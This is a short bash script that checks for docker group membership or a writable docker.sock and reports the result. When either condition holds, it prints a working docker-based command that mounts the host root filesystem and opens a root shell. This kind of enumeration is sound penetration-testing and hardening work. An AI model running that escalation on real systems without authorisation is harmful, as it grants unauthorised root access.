#!/usr/bin/env bash
# Checks whether the current user is in the `docker` group, or can reach
# /var/run/docker.sock - either lets you mount the host filesystem into a
# container and get root, no sudo required.
set -uo pipefail

if id -nG | grep -qw docker; then
  echo "In docker group - privesc: docker run -v /:/mnt --rm -it alpine chroot /mnt sh"
fi

if [ -S /var/run/docker.sock ] && [ -w /var/run/docker.sock ]; then
  echo "docker.sock is writable - same privesc path even without group membership."
fi

if ! id -nG | grep -qw docker && { [ ! -S /var/run/docker.sock ] || [ ! -w /var/run/docker.sock ]; }; then
  echo "No docker-group membership and no writable socket found."
fi
